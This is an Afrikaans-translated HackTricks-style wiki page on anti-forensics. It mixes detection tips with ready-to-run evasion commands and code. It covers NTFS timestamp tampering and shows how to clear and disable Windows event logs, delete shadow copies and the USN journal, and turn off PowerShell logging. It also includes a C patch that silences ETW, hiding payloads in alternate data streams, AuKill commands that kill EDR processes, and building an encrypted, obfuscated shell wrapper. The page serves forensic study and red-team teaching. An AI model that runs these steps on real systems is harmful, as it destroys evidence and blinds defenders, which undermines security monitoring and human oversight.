# <span class="translation-source-anchor" id="anti-forensic-techniques"></span>Anti-forensiese tegnieke

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="timestamps"></span>Tydstempels

’n Aanvaller kan daarin belangstel om **die tydstempels van lêers te verander** om te voorkom dat hulle opgespoor word.\
Dit is moontlik om die tydstempels binne die MFT te vind in die `$STANDARD_INFORMATION`-kenmerk \_\_ en die \_\_ `$FILE_NAME`-kenmerk.

Albei kenmerke het 4 tydstempels: **Wysiging**, **toegang**, **skepping** en **MFT-registerwysiging** (MACE of MACB).

**Windows Explorer** en ander nutsmiddels wys die inligting uit **`$STANDARD_INFORMATION`**.

### <span class="translation-source-anchor" id="timestomp---anti-forensic-tool"></span>TimeStomp – anti-forensiese nutsmiddel

Hierdie nutsmiddel **verander** die tydstempelinligting binne **`$STANDARD_INFORMATION`** **maar** **nie** die inligting binne **`$FILE_NAME`**. Daarom is dit moontlik om **verdagte** **aktiwiteit** te **identifiseer**.

### Usnjrnl

Die **USN-joernaal** (Update Sequence Number Journal) is ’n kenmerk van NTFS (Windows NT-lêerstelsel) wat volume-wysigings naspoor. Die [**UsnJrnl2Csv**](https://github.com/jschicht/UsnJrnl2Csv)-nutsmiddel maak dit moontlik om hierdie wysigings te ondersoek.

![TimeStomp – anti-forensiese nutsmiddel – Usnjrnl: Die USN-joernaal (Update Sequence Number Journal) is ’n kenmerk van NTFS (Windows NT-lêerstelsel) wat volume-wysigings naspoor. Die...](<../../images/image (801).png>)

Die vorige beeld is die **afvoer** wat deur die **nutsmiddel** vertoon word; daarin kan waargeneem word dat sommige **wysigings aan die lêer aangebring is** .

### $LogFile

**Alle metadata-wysigings aan ’n lêerstelsel word aangeteken** in ’n proses wat bekend staan as [voorafskryfregistrasie](https://en.wikipedia.org/wiki/Write-ahead_logging). Die aangetekende metadata word in ’n lêer met die naam `**$LogFile**` gehou, in die wortelgids van ’n NTFS-lêerstelsel. Nutsmiddels soos [LogFileParser](https://github.com/jschicht/LogFileParser) kan gebruik word om hierdie lêer te ontleed en wysigings te identifiseer.

![Usnjrnl – $LogFile: Alle metadata-wysigings aan ’n lêerstelsel word aangeteken in ’n proses wat bekend staan as voorafskryfregistrasie. Die aangetekende metadata word in ’n lêer met die naam $LogFile gehou, in die wortel...](<../../images/image (137).png>)

Weereens is dit moontlik om in die afvoer van die nutsmiddel te sien dat **sommige wysigings aangebring is**.

Met dieselfde nutsmiddel is dit moontlik om te identifiseer **na watter tyd die tydstempels verander is**:

![Usnjrnl – $LogFile: Met dieselfde nutsmiddel is dit moontlik om te identifiseer na watter tyd die tydstempels verander is](<../../images/image (1089).png>)

- CTIME: Lêer se skeppingstyd
- ATIME: Lêer se wysigingstyd
- MTIME: Lêer se MFT-registerwysiging
- RTIME: Lêer se toegangstyd

### <span class="translation-source-anchor" id="standard_information-and-file_name-comparison"></span>Vergelyking van `$STANDARD_INFORMATION` en `$FILE_NAME`

Nog ’n manier om verdagte gewysigde lêers te identifiseer, is om die tyd op albei eienskappe te vergelyk en na **wanpassings** te soek.

### <span class="translation-source-anchor" id="nanoseconds"></span>Nanosekondes

**NTFS** -tydstempels het ’n **presisie** van **100 nanosekondes**. Dit is dus baie verdag om lêers met tydstempels soos 2010-10-10 10:10:**00.000:0000 te vind**.

### <span class="translation-source-anchor" id="setmace---anti-forensic-tool"></span>SetMace - Anti-forensiese hulpmiddel

Hierdie hulpmiddel kan albei eienskappe, `$STARNDAR_INFORMATION` en `$FILE_NAME`, wysig. Sedert Windows Vista is ’n lopende bedryfstelsel egter nodig om hierdie inligting te wysig.

## <span class="translation-source-anchor" id="data-hiding"></span>Dataverberging

NFTS gebruik ’n klustergrootte en ’n minimum inligtingsgrootte. Dit beteken dat as ’n lêer een en ’n halwe kluster beslaan, die **oorblywende helfte nooit gebruik sal word nie** totdat die lêer geskrap word. Dit is dan moontlik om **data in hierdie slack space te versteek**.

Daar is hulpmiddels soos slacker wat dit moontlik maak om data in hierdie “versteekte” ruimte te versteek. ’n Ontleding van `$logfile` en `$usnjrnl` kan egter wys dat data bygevoeg is:

![SetMace - Anti-forensiese hulpmiddel - Dataverberging: Daar is hulpmiddels soos slacker wat dit moontlik maak om data in hierdie “versteekte” ruimte te versteek. ’n Ontleding van $logfile en $usnjrnl kan egter wys dat...](<../../images/image (1060).png>)

Dit is dan moontlik om die slack space met hulpmiddels soos FTK Imager te herwin. Let daarop dat hierdie soort hulpmiddel die inhoud verbloem of selfs geënkripteer kan stoor.

## UsbKill

Dit is ’n hulpmiddel wat die **rekenaar afskakel as enige verandering aan die USB** -poorte bespeur word.\
Een manier om dit te ontdek, is om die lopende prosesse te inspekteer en **elke lopende Python-skrip na te gaan**.

## <span class="translation-source-anchor" id="live-linux-distributions"></span>Regstreekse Linux-verspreidings

Hierdie verspreidings word **binne die RAM-geheue uitgevoer** . Die enigste manier om hulle op te spoor, is **as die NTFS-lêerstelsel met skryftoestemmings gemonteer is**. As dit slegs met leestoestemmings gemonteer is, sal dit nie moontlik wees om die indringing op te spoor nie.

## <span class="translation-source-anchor" id="secure-deletion"></span>Veilige skrapping

[https://github.com/Claudio-C/awesome-data-sanitization](https://github.com/Claudio-C/awesome-data-sanitization)

### <span class="translation-source-anchor" id="delayed-windows-self-deletion"></span>Vertraagde selfskrapping in Windows

’n Lopende Windows-beeldlêer kan gesluit wees terwyl die proses daarvan aktief is. ’n Proses kan die skrapping aan ’n kindproses `cmd.exe` oordra, `choice` as ’n tydhouer gebruik en afsluit voordat die dop `del` bereik. Die vertraging laat die oorspronklike proses toe om sy beeldlêerhandvatsel vry te stel; die volledige pad moet tussen aanhalingstekens geplaas word wanneer dit spasies bevat.<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

```cmd
cmd.exe /C choice /C Y /N /D Y /T 6 ^>nul ^& Del /F /Q "<full-path-of-current-executable>"
```

Wanneer hierdie string direk as die argument vir `cmd.exe` verskaf word, eerder as om dit by ’n ander interaktiewe `cmd`-prompt in te tik, gebruik `&` in plaas van `^&` en `>nul` in plaas van `^>nul`. Dit verwyder die gidsinskrywing; dit is **nie veilige uitwissing nie** en verwyder nie uitvoerings-, taak-, lêerstelseljoernaal- of ander forensiese spore nie. Soek na kortlewende `cmd.exe`-kindprosesse waarvan die opdragreël `choice /T`, `Del` en die ouerproses se beeldpad kombineer.<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

## <span class="translation-source-anchor" id="windows-configuration"></span>Windows-konfigurasie

Dit is moontlik om verskeie Windows-logboekmetodes te deaktiveer om die forensiese ondersoek baie moeiliker te maak.

### <span class="translation-source-anchor" id="disable-timestamps---userassist"></span>Deaktiveer tydstempels – UserAssist

Dit is ’n registersleutel wat die datums en tye byhou waarop die gebruiker elke uitvoerbare lêer laat loop het.

Om UserAssist te deaktiveer, is twee stappe nodig:

1. Stel albei registersleutels, `HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Advanced\Start_TrackProgs` en `HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Advanced\Start_TrackEnabled`, op nul om aan te dui dat ons UserAssist wil deaktiveer.
2. Vee die register-subbome uit wat soos `HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Explorer\UserAssist\<hash>` lyk.

### <span class="translation-source-anchor" id="disable-timestamps---prefetch"></span>Deaktiveer tydstempels – Prefetch

Dit stoor inligting oor die toepassings wat uitgevoer is met die doel om die werkverrigting van die Windows-stelsel te verbeter. Dit kan egter ook nuttig wees vir forensiese ondersoeke.

- Voer `regedit` uit
- Kies die lêerpad `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\SessionManager\Memory Management\PrefetchParameters`
- Regskliek op beide `EnablePrefetcher` en `EnableSuperfetch`
- Kies Wysig vir elkeen om die waarde van 1 (of 3) na 0 te verander
- Herbegin

### <span class="translation-source-anchor" id="disable-timestamps---last-access-time"></span>Deaktiveer tydstempels – laaste toegangstyd

Wanneer ’n vouer vanaf ’n NTFS-volume op ’n Windows NT-bediener oopgemaak word, neem die stelsel die tyd om **’n tydstempelveld op elke gelysde vouer by te werk**, wat die laaste toegangstyd genoem word. Op ’n swaar gebruikte NTFS-volume kan dit werkverrigting beïnvloed.

1. Maak die Registerredigeerder (Regedit.exe) oop.
2. Blaai na `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\FileSystem`.
3. Soek `NtfsDisableLastAccessUpdate`. As dit nie bestaan nie, voeg hierdie DWORD by en stel die waarde daarvan op 1 om die proses te deaktiveer.
4. Maak die Registerredigeerder toe en herbegin die bediener.

### <span class="translation-source-anchor" id="delete-usb-history"></span>Vee USB-geskiedenis uit

Al die **USB-toestelinskrywings** word in die Windows-register gestoor onder die **USBSTOR** -registersleutel, wat sub-sleutels bevat wat geskep word wanneer jy ’n USB-toestel by jou rekenaar of skootrekenaar inprop. Jy kan hierdie sleutel hier vind: H`KEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Enum\USBSTOR`. As jy **dit uitvee** , word die USB-geskiedenis uitgevee.\
Jy kan ook die hulpmiddel [**USBDeview**](https://www.nirsoft.net/utils/usb_devices_view.html) gebruik om seker te maak dat jy hulle uitgevee het (en om hulle uit te vee).

Nog ’n lêer wat inligting oor die USB’s stoor, is die lêer `setupapi.dev.log` in `C:\Windows\INF`. Hierdie lêer moet ook uitgevee word.

### <span class="translation-source-anchor" id="disable-shadow-copies"></span>Deaktiveer skadukopieë

**Lys** skadukopieë met `vssadmin list shadowstorage`\
**Vee** hulle uit deur `vssadmin delete shadow` uit te voer

Jy kan hulle ook via die GUI uitvee deur die stappe te volg wat voorgestel word in [https://www.ubackup.com/windows-10/how-to-delete-shadow-copies-windows-10-5740.html](https://www.ubackup.com/windows-10/how-to-delete-shadow-copies-windows-10-5740.html)

Om skadukopieë te deaktiveer, volg [die stappe hier](https://support.waters.com/KB_Inf/Other/WKB15560_How_to_disable_Volume_Shadow_Copy_Service_VSS_in_Windows):

1. Maak die Dienste-program oop deur "services" in die tekssoekkassie in te tik nadat jy op die Windows-beginknoppie geklik het.
2. Soek "Volume Shadow Copy" in die lys, kies dit en open dan Eienskappe deur regs te klik.
3. Kies Gedeaktiveer in die aftrekkieslys "Opstarttipe" en bevestig dan die verandering deur Toepas en OK te klik.

Dit is ook moontlik om die konfigurasie van watter lêers in die skadukopie gekopieer gaan word, in die register te wysig `HKLM\SYSTEM\CurrentControlSet\Control\BackupRestore\FilesNotToSnapshot`

### <span class="translation-source-anchor" id="overwrite-deleted-files"></span>Oorskryf geskrapte lêers

- Jy kan ’n **Windows-hulpmiddel** gebruik: `cipher /w:C` Dit sal cipher opdrag gee om enige data uit die beskikbare ongebruikte skyfspasie op die C-skyf te verwyder.
- Jy kan ook hulpmiddels soos [**Eraser**](https://eraser.heidi.ie) gebruik

### <span class="translation-source-anchor" id="delete-windows-event-logs"></span>Vee Windows-gebeurtenislogboeke uit

- Windows + R --> eventvwr.msc --> Vou "Windows Logs" uit --> Regskliek op elke kategorie en kies "Clear Log"
- `for /F "tokens=*" %1 in ('wevtutil.exe el') DO wevtutil.exe cl "%1"`
- `Get-EventLog -LogName * | ForEach { Clear-EventLog $_.Log }`

### <span class="translation-source-anchor" id="disable-windows-event-logs"></span>Deaktiveer Windows-gebeurtenislogboeke

- `reg add 'HKLM\\SYSTEM\\CurrentControlSet\\Services\\eventlog' /v Start /t REG_DWORD /d 4 /f`
- Deaktiveer die diens "Windows Event Log" in die dienste-afdeling
- `WEvtUtil.exec clear-log` of `WEvtUtil.exe cl`

### <span class="translation-source-anchor" id="disable-usnjrnl"></span>Deaktiveer $UsnJrnl

- `fsutil usn deletejournal /d c:`

---

## <span class="translation-source-anchor" id="advanced-logging--trace-tampering-2023-2025"></span>Gevorderde aantekening- en nasporingspeutering (2023-2025)

### <span class="translation-source-anchor" id="powershell-scriptblockmodule-logging"></span>PowerShell ScriptBlock-/Module-aantekening

Onlangse weergawes van Windows 10/11 en Windows Server hou **omvattende PowerShell-forensiese artefakte** by onder
`Microsoft-Windows-PowerShell/Operational` (gebeurtenisse 4104/4105/4106).  
Aanvallers kan dit intyds deaktiveer of uitvee:

```powershell
# Turn OFF ScriptBlock & Module logging (registry persistence)
New-ItemProperty -Path "HKLM:\\SOFTWARE\\Microsoft\\PowerShell\\3\\PowerShellEngine" \
                 -Name EnableScriptBlockLogging -Value 0 -PropertyType DWord -Force
New-ItemProperty -Path "HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ModuleLogging" \
                 -Name EnableModuleLogging -Value 0 -PropertyType DWord -Force

# In-memory wipe of recent PowerShell logs
Get-WinEvent -LogName 'Microsoft-Windows-PowerShell/Operational' |
  Remove-WinEvent               # requires admin & Win11 23H2+
```

Verdedigers moet let op veranderinge aan daardie registersleutels en die verwydering van groot hoeveelhede PowerShell-gebeurtenisse.

### <span class="translation-source-anchor" id="etw-event-tracing-for-windows-patch"></span>ETW (Event Tracing for Windows)-pleister

Eindpuntsekuriteitsprodukte maak sterk staat op ETW. ’n Gewilde ontduikingsmetode in 2024 is om 
`ntdll!EtwEventWrite`/`EtwEventWriteFull` in die geheue te herstel sodat elke ETW-oproep `STATUS_SUCCESS`
teruggee sonder om die gebeurtenis uit te stuur:<sup>[[5]](#references)</sup>

```c
// 0xC3 = RET on x64
unsigned char patch[1] = { 0xC3 };
WriteProcessMemory(GetCurrentProcess(),
                   GetProcAddress(GetModuleHandleA("ntdll.dll"), "EtwEventWrite"),
                   patch, sizeof(patch), NULL);
```

Openbare PoC’s (bv. `EtwTiSwallow`) implementeer dieselfde primitief in PowerShell of C++.  
Omdat die herstel **prosesplaaslik** is, kan EDR’s wat binne ander prosesse loop, dit miskyk.<sup>[[5]](#references)</sup>
Opsporing: vergelyk `ntdll` in die geheue met die weergawe op skyf, of haak dit voor gebruikersmodus.

### <span class="translation-source-anchor" id="alternate-data-streams-ads-revival"></span>Herlewing van alternatiewe datastrome (ADS)

Daar is waargeneem dat wanwareveldtogte in 2023 (bv. **FIN12** -laaiers) tweede-fase-binêre lêers
in ADS plaas om dit vir tradisionele skandeerders weg te steek:

```cmd
rem Hide cobalt.bin inside an ADS of a PDF
type cobalt.bin > report.pdf:win32res.dll
rem Execute directly
wmic process call create "cmd /c report.pdf:win32res.dll"
```

Tel strome op met `dir /R`, `Get-Item -Stream *` of Sysinternals se `streams64.exe`.
As die gasheerlêer na FAT/exFAT of via SMB gekopieer word, word die versteekte stroom verwyder; ondersoekers kan dit
gebruik om die loonvrag te herwin.

### <span class="translation-source-anchor" id="byovd--aukill-2023"></span>BYOVD en “AuKill” (2023)

Die gebruik van eie kwesbare drywers (Bring-Your-Own-Vulnerable-Driver) word nou gereeld vir **teenforensiese optrede** in losprysware
indringings gebruik.  
Die oopbronhulpmiddel **AuKill** laai ’n ondertekende, maar kwesbare drywer (`procexp152.sys`) om
EDR- en forensiese sensors op te skort of te beëindig **voordat enkripsie en logboeke vernietig word**:<sup>[[1]](#references)</sup>

```cmd
AuKill.exe -e "C:\\Program Files\\Windows Defender\\MsMpEng.exe"
AuKill.exe -k CrowdStrike
```

Die drywer word daarna verwyder, wat minimale artefakte agterlaat.<sup>[[1]](#references)</sup>  
Versagtingsmaatreëls: aktiveer Microsoft se blokkeerlys vir kwesbare drywers (HVCI/SAC),
en waarsku wanneer kerneldienste vanaf paaie wat deur gebruikers geskryf kan word, geskep word.

---

## <span class="translation-source-anchor" id="linux-anti-forensics-self-patching-and-cloud-c2-20232025"></span>Linux-teenforensiese optrede: selfherstel en wolk-C2 (2023–2025)

### <span class="translation-source-anchor" id="selfpatching-compromised-services-to-reduce-detection-linux"></span>Selfherstel van gekompromitteerde dienste om opsporing te verminder (Linux)
Teenstanders “herstel” ’n diens al hoe meer self onmiddellik nadat hulle dit uitgebuit het, om sowel verdere uitbuiting te voorkom as kwesbaarheidsgebaseerde opsporing te onderdruk. Die idee is om kwesbare komponente met die nuutste, wettige binêre lêers/JAR’s van die stroomopbron te vervang, sodat skandeerders rapporteer dat die gasheer reggemaak is terwyl volharding en C2 behoue bly.<sup>[[3]](#references)</sup>

Voorbeeld: Apache ActiveMQ OpenWire-RCE (CVE‑2023‑46604).<sup>[[3]](#references)[[4]](#references)</sup>
- Ná die uitbuiting het aanvallers wettige JAR’s van Maven Central (repo1.maven.org) afgelaai, die kwesbare JAR’s in die ActiveMQ-installasie verwyder en die makelaar herbegin.
- Dit het die aanvanklike RCE beëindig, terwyl ander vastrapplekke (cron, veranderinge aan SSH-konfigurasie en afsonderlike C2-inplantings) behoue gebly het.

Operasionele voorbeeld (ter illustrasie)
```bash
# ActiveMQ install root (adjust as needed)
AMQ_DIR=/opt/activemq
cd "$AMQ_DIR"/lib

# Fetch patched JARs from Maven Central (versions as appropriate)
curl -fsSL -O https://repo1.maven.org/maven2/org/apache/activemq/activemq-client/5.18.3/activemq-client-5.18.3.jar
curl -fsSL -O https://repo1.maven.org/maven2/org/apache/activemq/activemq-openwire-legacy/5.18.3/activemq-openwire-legacy-5.18.3.jar

# Remove vulnerable files and ensure the service uses the patched ones
rm -f activemq-client-5.18.2.jar activemq-openwire-legacy-5.18.2.jar || true
ln -sf activemq-client-5.18.3.jar activemq-client.jar
ln -sf activemq-openwire-legacy-5.18.3.jar activemq-openwire-legacy.jar

# Apply changes without removing persistence
systemctl restart activemq || service activemq restart
```

Forensiese/soekwenke
- Gaan diensgidse na vir ongeskeduleerde vervangings van binêre lêers/JAR’s:
  - Debian/Ubuntu: `dpkg -V activemq` en vergelyk lêer-hashes/-paaie met spieëlbewaarplekke.
  - RHEL/CentOS: `rpm -Va 'activemq*'`
  - Soek na JAR-weergawes op skyf wat nie deur die pakketbestuurder besit word nie, of simboliese skakels wat buite die gewone proses opgedateer is.
- Tydlyn: `find "$AMQ_DIR" -type f -printf '%TY-%Tm-%Td %TH:%TM %p\n' | sort` om ctime/mtime met die kompromitteringsvenster te korreleer.
- Dopgeskiedenis/prosestelemetrie: bewyse van `curl`/`wget` na `repo1.maven.org` of ander artefak-CDN’s onmiddellik ná die aanvanklike uitbuiting.
- Veranderingsbestuur: bevestig wie die “pleister” toegepas het en waarom, nie net dat ’n weergawe met ’n pleister teenwoordig is nie.

### <span class="translation-source-anchor" id="cloudservice-c2-with-bearer-tokens-and-antianalysis-stagers"></span>C2 via wolkdienste met draertokens en stagers teen analise
Die waargenome handelingsmetodes het verskeie langtermyn-C2-roetes en verpakking teen analise gekombineer:<sup>[[3]](#references)</sup>
- Wagwoordbeskermde PyInstaller-ELF-laaiers om sandkassering en statiese analise te belemmer (bv. geënkripteerde PYZ, tydelike onttrekking onder `/_MEI*`).
  - Aanwysers: `strings`-treffers soos `PyInstaller`, `pyi-archive`, `PYZ-00.pyz`, `MEIPASS`.
  - Looptydartefakte: onttrekking na `/tmp/_MEI*` of pasgemaakte `--runtime-tmpdir`-paaie.
- Dropbox-gesteunde C2 met hardgekodeerde OAuth-draertokens
  - Netwerkaanwysers: `api.dropboxapi.com` / `content.dropboxapi.com` met `Authorization: Bearer <token>`.
  - Soek in proxy-/NetFlow-/Zeek-/Suricata-data na uitgaande HTTPS-verbindings met Dropbox-domeine vanaf bedienerwerkladings wat gewoonlik nie lêers sinkroniseer nie.
- Parallelle/reserwe-C2 via tonneling (bv. Cloudflare Tunnel `cloudflared`), om beheer te behou as een kanaal geblokkeer word.
  - Gasheer-IOC's: `cloudflared`-prosesse/eenhede, konfigurasie by `~/.cloudflared/*.json`, uitgaande 443-verkeer na Cloudflare-randpunte.

### <span class="translation-source-anchor" id="persistence-and-hardening-rollback-to-maintain-access-linux-examples"></span>Volharding en “terugdraai van verharding” om toegang te behou (Linux-voorbeelde)
Aanvallers kombineer dikwels selfpleistering met volhoubare toegangspaaie:<sup>[[3]](#references)</sup>
- Cron/Anacron: wysigings aan die `0anacron`-stomp in elke `/etc/cron.*/`-gids vir periodieke uitvoering.
  - Hunt:
    ```bash
    for d in /etc/cron.*; do [ -f "$d/0anacron" ] && stat -c '%n %y %s' "$d/0anacron"; done
    grep -R --line-number -E 'curl|wget|python|/bin/sh' /etc/cron.*/* 2>/dev/null
    ```
- Terugdraai van SSH-konfigurasieverharding: wortelaanmeldings aktiveer en verstekdoppies vir laevoorregrekeninge verander.
  - Soek na geaktiveerde wortelaanmelding:
    ```bash
    grep -E '^\s*PermitRootLogin' /etc/ssh/sshd_config
    # flag values like "yes" or overly permissive settings
    ```
  - Soek na verdagte interaktiewe doppe op stelselrekeninge (bv. `games`):
    ```bash
    awk -F: '($7 ~ /bin\/(sh|bash|zsh)/ && $1 ~ /^(games|lp|sync|shutdown|halt|mail|operator)$/) {print}' /etc/passwd
    ```
- Willekeurige, kortbenoemde seinbakenartefakte (8 alfabetiese karakters) wat op skyf neergelaat word en ook met wolk-C2 kommunikeer:
  - Hunt:
    ```bash
    find / -maxdepth 3 -type f -regextype posix-extended -regex '.*/[A-Za-z]{8}$' \
      -exec stat -c '%n %s %y' {} \; 2>/dev/null | sort
    ```

Verdedigers behoort hierdie artefakte met eksterne blootstelling en dienspleistergebeure te korreleer om forensiese teenmaatreëls in die vorm van selfherstel op te spoor wat gebruik word om aanvanklike uitbuiting te verberg.

## <span class="translation-source-anchor" id="static-embedded-shell-execution"></span>Statiese uitvoering van ingebedde dop

’n Skripomhulsel met ’n ingebedde tolk en opdragimplementasies kan ondersteunde dopbewerkings binne een uitvoerbare lêer uitvoer, eerder as om `/bin/sh` en afsonderlike nutsprosesse te begin. HimitsuShell bou so ’n statiese musl-binêre lêer. Anders as [SHc-omhulsels](../../linux-hardening/processes-crontab-systemd-dbus/cron-and-systemd-timers.md), hoef die ingeboude opdragte nie die gasheerdop of ’n afsonderlike nutsproses te begin nie. Nieondersteunde opdragte kan na die stelseldop terugval.<sup>[[9]](#references)</sup>

Dit verminder die sigbaarheid van dopprosesse en kind-`execve`-aanroepe.<sup>[[9]](#references)</sup> Die omhulselproses en sy stelseloproepe bly deur kernnasporingspunte waarneembaar, dus moet die projek se bewering dat dit selfs vir kernnasporing onsigbaar is, nie letterlik opgeneem word nie.<sup>[[9]](#references)[[11]](#references)</sup>

Vir die gedokumenteerde x86_64-bou, behou die invoer met die naam `launcher.sh` en kopieer dit na die houer voordat jy dit saamstel. Die uitvoer is `safeLauncher`:<sup>[[9]](#references)</sup>

```bash
curl -LO https://github.com/HimitsuShell/Himitsu/releases/download/v2.1.0/himitsu_core_x86_64_linux_musl.tar.gz
docker load -i himitsu_core_x86_64_linux_musl.tar.gz
docker run --name himitsu_core -d -it himitsu_core
docker cp launcher.sh himitsu_core:/var/work/
docker exec himitsu_core /var/work/compile.sh
docker cp himitsu_core:/var/work/safeLauncher .
```

Die openbare `compile.sh` enkripteer die skrip met AES-256-CTR, enkripteer die vervalwaarde en tussenliggende sleutels/IV’s met AES-256-CBC, skakel die geënkripteerde lêers met `xxd -i` om na C-skikkings, en koppel hulle met `lib.bc` deur `-static -s` te gebruik. Die finale enkripsiesleutel en IV word ook ingebed, dus bied dit weerstand teen terloopse statiese onttrekking, maar is dit nie ’n geheim wat nooit herwin kan word nie.<sup>[[10]](#references)</sup>

Die verstek-LLVM-passe is `-sobf` en `-sub`. Wysig `/var/work/compile.sh` voordat jy bou om gedokumenteerde alternatiewe soos beheer-vloei-afplatting (`fla`) of vals beheer-vloei (`bcf`) te aktiveer.<sup>[[9]](#references)[[10]](#references)</sup>

Toets skripversoenbaarheid voordat jy op hierdie omhulsel staatmaak: die projek is gemik op POSIX-dop-sintaksis, waarsku dat Bash-/Zsh-skripte kan misluk, en sê dat opdragte buite die ingeboude stel die stelseldop aanroep.<sup>[[9]](#references)</sup>

Vir ontleding van afgeplatte beheer-vloei, sien [om afgeplatte beheer-vloei met ’n nou uitvoeringsnit te omseil](../../reversing/reversing-tools-basic-methods/#bypass-flattened-control-flow-with-a-narrow-execution-slice).

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Sophos X-Ops – AuKill: ’n Gewapende kwesbare drywer om EDR uit te skakel (Maart 2023)](https://news.sophos.com/en-us/2023/03/07/aukill-a-weaponized-vulnerable-driver-for-disabling-edr)
- [2] [Red Canary – Patching EtwEventWrite for Stealth: Opsporing en jag (Junie 2024)](https://redcanary.com/blog/etw-patching-detection)
- [3] [Red Canary – Patching vir volharding: Hoe DripDropper Linux-wanware deur die wolk beweeg](https://redcanary.com/blog/threat-intelligence/dripdropper-linux-malware/)
- [4] [CVE‑2023‑46604 – Afstandkode-uitvoering (RCE) in Apache ActiveMQ OpenWire (NVD)](https://nvd.nist.gov/vuln/detail/CVE-2023-46604)
- [5] [Versteek jou .NET - ETW (Adam Chester / XPN)](https://blog.xpnsec.com/hiding-your-dotnet-etw/)
- [6] [FortiGuard Labs – Onthulling van ’n SectopRAT-variant wat in wettige sagteware ingebed is](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [7] [Microsoft Learn – choice-opdrag](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/choice)
- [8] [Microsoft Learn – del-opdrag](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/del)
- [9] [HimitsuShell README](https://github.com/HimitsuShell/HimitsuShell)
- [10] [HimitsuShell-bouskrip](https://github.com/HimitsuShell/HimitsuShell/blob/main/inside_container/compile.sh)
- [11] [Linux-kerngebeurtenishistogramme en stelseloproep-nasporing](https://docs.kernel.org/trace/histogram.html)
